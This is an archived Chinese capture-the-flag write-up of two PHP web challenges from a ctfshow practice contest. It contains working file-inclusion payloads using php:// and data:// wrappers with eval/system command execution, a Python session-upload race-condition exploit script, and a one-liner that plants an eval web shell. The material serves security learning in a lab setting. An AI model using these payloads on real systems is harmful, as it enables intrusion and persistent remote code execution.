---
title: ctfshow36D练手赛
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2025/11/30/ctfshow36D%E7%BB%83%E6%89%8B%E8%B5%9B
published_at: '2025-11-30'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 试了一下get传参，大概率是文件包含了，伪协议直接打 这点之前lilctf里面也用到过，test不是filter可选的参数，所以是不影响的，但是不知道flag的文件名，只能试试data了 抓包给name和pass先随便传点，发现cookie里面有个hash值，说不定就是md5($secret.$name)，给pass传...
license: 版权归原作者所有
content_hash: sha256:bcebe7efadc058535411e2e3c2f2a7d87d8ee342bd7d65029707421f8dbe58fd
---

> **原文标题**：ctfshow36D练手赛
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2025/11/30/ctfshow36D%E7%BB%83%E6%89%8B%E8%B5%9B>
> **发布日期**：2025-11-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 不知所措.jpg

```tex
php
$file must has test
```

试了一下get传参，大概率是文件包含了，伪协议直接打

```tex
?file=php://filter/read=convert.base64-encode/test/resource=index.
```

这点之前lilctf里面也用到过，test不是filter可选的参数，所以是不影响的，但是不知道flag的文件名，只能试试data了

```tex
?file=data://text/plain,<?=eval($_GET[a]);?>test&a=system('tac /F*');
```

## easyshell

```tex
username/password error<html>
<!--md5($secret.$name)===$pass -->
</html>
```

抓包给name和pass先随便传点，发现cookie里面有个hash值，说不定就是md5($secret.$name)，给pass传入试一试，ok，拿到flflflflag.php，浏览器访问会跳转，我们依旧抓包，然后后面就是一个文件包含

```php
<?php
$file=$_GET['file'];
if(preg_match('/data|input|zip/is',$file)){
	die('nonono');
}
@include($file);
echo 'include($_GET["file"])';
?>
```

filter伪协议把flflflflag.php的源码拿到，我是先尝试了日志包含但是一直没回显，可能就是文件位置错了！试下session包含

```python
import io
import requests
import threading

sessid="flag"
url="http://0e1f2cca-e2cb-408d-8f4f-6c42b1999025.challenge.ctf.show/flflflflag.php"

def write(session):                          #打入session文件
    while event.is_set():
        f=io.BytesIO(b'a'*1024*50)
        r=session.post(
            url=url,
            cookies={'PHPSESSID':sessid},
            data={
                "PHP_SESSION_UPLOAD_PROGRESS":"<?php phpinfo();?>"
            },
            files={"file":('feii.txt',f)}
        )

def read(session):                          #读取session文件进行条件竞争
    while event.is_set():

        r=session.get(url=url, params = {"file":"/tmp/sess_flag"})

        if 'feii.txt' in r.text:
            print("[+] 成功写入！响应：")
            print(r.text)
            event.clear()
        else :
            print("[-] 继续尝试...")

if __name__=='__main__':
    event=threading.Event()
    event.set()
    with requests.session() as sess:
        for i in range(1,30):
            threading.Thread(target=write,args=(sess,)).start()

        for i in range(1,30):
            threading.Thread(target=read,args=(sess,)).start()
```

先试了最简单的phpinfo，直接就拿到了flag，然后disable_functions把命令执行的函数都给ban了！我用scandir扫描了目录/var/log/下没有nginx但是有个apache2这就不懂了，然后又试了/var/log/apache2/access.log，这里面好像没内容

最后发现还可以这样写马，利用fputs和fopen

```tex
<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST[1]);?>');?>
```

然后用蚁剑的插件绕过一下就好了
